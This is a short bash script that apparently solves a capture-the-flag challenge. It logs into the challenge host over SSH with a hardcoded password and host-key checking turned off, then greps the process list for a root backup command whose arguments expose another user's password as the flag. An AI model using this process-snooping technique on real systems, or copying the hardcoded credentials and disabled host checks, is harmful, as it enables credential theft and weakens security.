#!/usr/bin/env bash
set -euo pipefail

HOST="challenges.ringzer0ctf.com"
PORT="10089"
USER="morpheus"
PASS="VNZDDLq2x9qXCzVdABbR1HOtz"
NONCE="${1:?nonce required}"

sshpass -p "$PASS" ssh \
  -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/tmp/rz_known_hosts \
  -o ConnectTimeout=15 \
  -p "$PORT" "$USER@$HOST" \
  "nonce=\$(cat); echo NONCE:\$nonce; ps auxww 2>/dev/null | grep '/root/backup.sh -u trinity -p Flag-' | grep -v grep | head -1" <<<"$NONCE"
